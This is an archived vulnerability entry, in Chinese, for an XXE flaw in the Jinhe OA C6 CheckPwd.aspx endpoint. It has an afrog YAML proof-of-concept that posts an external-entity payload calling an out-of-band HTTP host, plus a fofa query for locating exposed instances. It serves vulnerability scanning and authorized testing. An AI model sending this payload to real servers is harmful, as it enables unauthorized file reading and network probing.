---
title: 'jinhe-oa-checkwwd-xxe: 金和OA CheckPwd.aspx XXE漏洞'
cve: ''
severity: 高危
type: ''
vendor: 金和
product: jinhe-oa
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/jinhe-oa-checkwwd-xxe.yaml
biupoc_url: https://poc.biu.life/ti/TB9tXzf-atpC1waMxTeR8c3AXQl7mPp6Ra6m81t0LWeIyfoe3-3YIPpwxfOie7kL5_f9vXNojE3rOxiuWrSggptOVuHJk7GHIbHJHzgk
references:
- https://mrxn.net/jswz/jhsoft-CheckPwd-xxe.html
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E9%87%91%E5%92%8COA/%E9%87%91%E5%92%8COA-C6%E7%B3%BB%E7%BB%9F%E6%8E%A5%E5%8F%A3ActionDataSet%E5%AD%98%E5%9C%A8XXE%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/tag/%E9%87%91%E5%92%8Coa
- https://mrxn.net/jswz/page/15
- https://www.yingjikeji.cn/sys-nd/667.html
---

# jinhe-oa-checkwwd-xxe: 金和OA CheckPwd.aspx XXE漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/TB9tXzf-atpC1waMxTeR8c3AXQl7mPp6Ra6m81t0LWeIyfoe3-3YIPpwxfOie7kL5_f9vXNojE3rOxiuWrSggptOVuHJk7GHIbHJHzgk) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：jinhe-oa
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

金和网络是专业信息化服务商,为城市监管部门提供了互联网+监管解决方案,为企事业单位提供组织协同OA系统开发平台,电子政务一体化平台,智慧电商平台等服务。金和OA C6 CheckPwd.aspx 接口处存在XXE漏洞，未授权的攻击者可以通过此漏洞读取服务器上敏感文件或探测内网服务信息，进一步利用可导致服务器失陷。fofa: app="金和网络-金和OA"

## PoC

```yaml
id: jinhe-oa-checkwwd-xxe

info:
  name: 金和OA CheckPwd.aspx XXE漏洞
  author: AVIC123
  severity: high
  verified: true
  description: |-
    金和网络是专业信息化服务商,为城市监管部门提供了互联网+监管解决方案,为企事业单位提供组织协同OA系统开发平台,电子政务一体化平台,智慧电商平台等服务。金和OA C6 CheckPwd.aspx 接口处存在XXE漏洞，未授权的攻击者可以通过此漏洞读取服务器上敏感文件或探测内网服务信息，进一步利用可导致服务器失陷。
    fofa: app="金和网络-金和OA"
  reference:
    - https://mrxn.net/jswz/jhsoft-CheckPwd-xxe.html
  tags: jinhe,oa,XXE
  created: 2025/08/20

set:
  oob: oob()
  oobHTTP: oob.HTTP
  hostname: request.url.host

rules:
  r0:
    request:
      method: POST
      path: /c6/Jhsoft.Web.workflat/CheckPwd.aspx/
      headers:
        Content-Type: application/xml
      body: |
        <?xml version="1.0" encoding="UTF-8"?>
        <!DOCTYPE root [
        <!ENTITY % remote SYSTEM "{{oobHTTP}}/xxe_test">
        %remote;]>
    expression: response.status == 200 && oobCheck(oob, oob.ProtocolHTTP, 3)

expression: r0()
```

独立文件：[`pocs/2025/2025_jinhe-oa-checkwwd-xxe-金和oa-checkpwd-aspx-xxe漏洞.yaml`](../../pocs/2025/2025_jinhe-oa-checkwwd-xxe-金和oa-checkpwd-aspx-xxe漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/jinhe-oa-checkwwd-xxe.yaml
- https://mrxn.net/jswz/jhsoft-CheckPwd-xxe.html
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E9%87%91%E5%92%8COA/%E9%87%91%E5%92%8COA-C6%E7%B3%BB%E7%BB%9F%E6%8E%A5%E5%8F%A3ActionDataSet%E5%AD%98%E5%9C%A8XXE%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/tag/%E9%87%91%E5%92%8Coa
- https://mrxn.net/jswz/page/15
- https://www.yingjikeji.cn/sys-nd/667.html
